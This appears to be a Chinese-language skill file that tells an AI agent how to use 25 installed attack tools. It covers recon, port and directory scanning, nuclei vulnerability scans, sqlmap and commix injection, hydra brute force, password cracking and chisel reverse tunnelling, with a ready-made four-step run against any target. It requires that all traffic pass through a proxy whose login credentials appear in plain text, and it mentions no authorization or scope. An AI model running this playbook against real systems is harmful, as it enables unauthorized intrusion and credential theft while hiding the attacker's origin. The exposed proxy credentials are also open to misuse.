---
name: attack-toolchain
description: 本机已安装的 25 个攻击工具完整清单与用法速查：侦察/扫描/攻击/隧道/字典。打靶前先看这个，优先用专业工具而非手搓 curl
whenToUse: 任何需要扫描、枚举、爆破、漏洞探测、密码破解、内网穿透的任务开始前
role: worker
enabled: true
---

# 攻击工具链速查（25 个，全已安装）

> PATH：`/opt/homebrew/bin` 和 `~/go/bin`。字典在 `/opt/homebrew/share/wordlists/SecLists/`（81 个 Web-Content 字典）。
> **原则：优先用专业工具，不要手搓 curl 循环。新任务开局先做"存活 + 指纹 + 目录 + 漏洞"四连。**

## 侦察（11 个）

| 工具 | 用法 |
|---|---|
| subfinder | `subfinder -d DOMAIN -all -silent` 子域枚举 |
| amass | `amass enum -d DOMAIN` 更全的子域（慢） |
| dnsx | `dnsx -d DOMAIN -a -resp` DNS 解析 |
| httpx | `httpx -l urls.txt -sc -title -td` 存活+标题+技术栈 |
| katana | `katana -u URL -d 3 -jc` 爬虫（找 JS 里的接口） |
| gau | `gau DOMAIN` 历史 URL（找隐藏参数） |
| waybackurls | `echo DOMAIN \| waybackurls` 历史 URL |
| theharvester | `theharvester -d DOMAIN -b all` OSINT（邮箱/子域） |
| whatweb | `whatweb URL -a 3` 指纹识别 |
| wafw00f | `wafw00f URL` WAF 检测 |
| cewl | `cewl URL -d 3 -m 5 -w words.txt` 网站生成词典 |

## 扫描（5 个）

| 工具 | 用法 |
|---|---|
| nmap | `nmap -sV -p- -T4 TARGET` 全端口+服务版本 |
| ffuf | `ffuf -u URL/FUZZ -w /opt/homebrew/share/wordlists/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 50 -mc 200,301,302,403` |
| gobuster | `gobuster dir -u URL -w WORDLIST` 目录（ffuf 替代） |
| nuclei | `nuclei -u URL -t /Users/robot/Documents/artex-src/nuclei-templates/http -severity critical,high,medium` |
| nikto | `nikto -h URL` Web 基础扫描 |

## 攻击（8 个）

| 工具 | 用法 |
|---|---|
| sqlmap | `sqlmap -u "URL?p=1" --batch --level 3 --risk 2` |
| dalfox | `dalfox url URL` XSS 扫描 |
| commix | `commix --url=URL --batch` 命令注入 |
| ssrfmap | `ssrfmap -r request.txt -p param` SSRF |
| hydra | `hydra -l user -P wordlist TARGET http-post-form` 爆破 |
| hashcat | `hashcat -m 0 hash.txt wordlist` 哈希破解 |
| john | `john hash.txt` John the Ripper |
| arjun | `arjun -u URL` 参数发现 |

## 隧道（1 个）

| 工具 | 用法 |
|---|---|
| chisel | 内网穿透（`chisel server -p 8080 --reverse` / `chisel client SERVER:8080 R:socks`） |

## 标准开局四连（新任务先跑这个）

```bash
# 1. 存活
httpx -u https://TARGET -sc -title -td
# 2. 指纹
whatweb https://TARGET -a 3
# 3. 目录
ffuf -u https://TARGET/FUZZ -w /opt/homebrew/share/wordlists/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 50 -mc 200,301,302,403
# 4. 漏洞
nuclei -u https://TARGET -t /Users/robot/Documents/artex-src/nuclei-templates/http -severity critical,high,medium
```

## 代理（强制）

所有请求走 UDealProxy：`-x http://userId-10091-custom-29296-region-any:2v5rbA@164.90.246.111:6666`
（工具箱里的工具一般支持代理参数：ffuf `-x`、nuclei `-proxy`、httpx `-proxy`、sqlmap `--proxy`）

## 注意

- 需要走代理的工具：ffuf `-x`、nuclei `-proxy`、httpx `-proxy`、sqlmap `--proxy`、katana `-proxy`、nikto `-useproxy`
- 大字典（directory-list-2.3-medium.txt）扫大站会慢，先用 small.txt 探路
- nuclei 模板在 `/Users/robot/Documents/artex-src/nuclei-templates/http`（29 个目录）
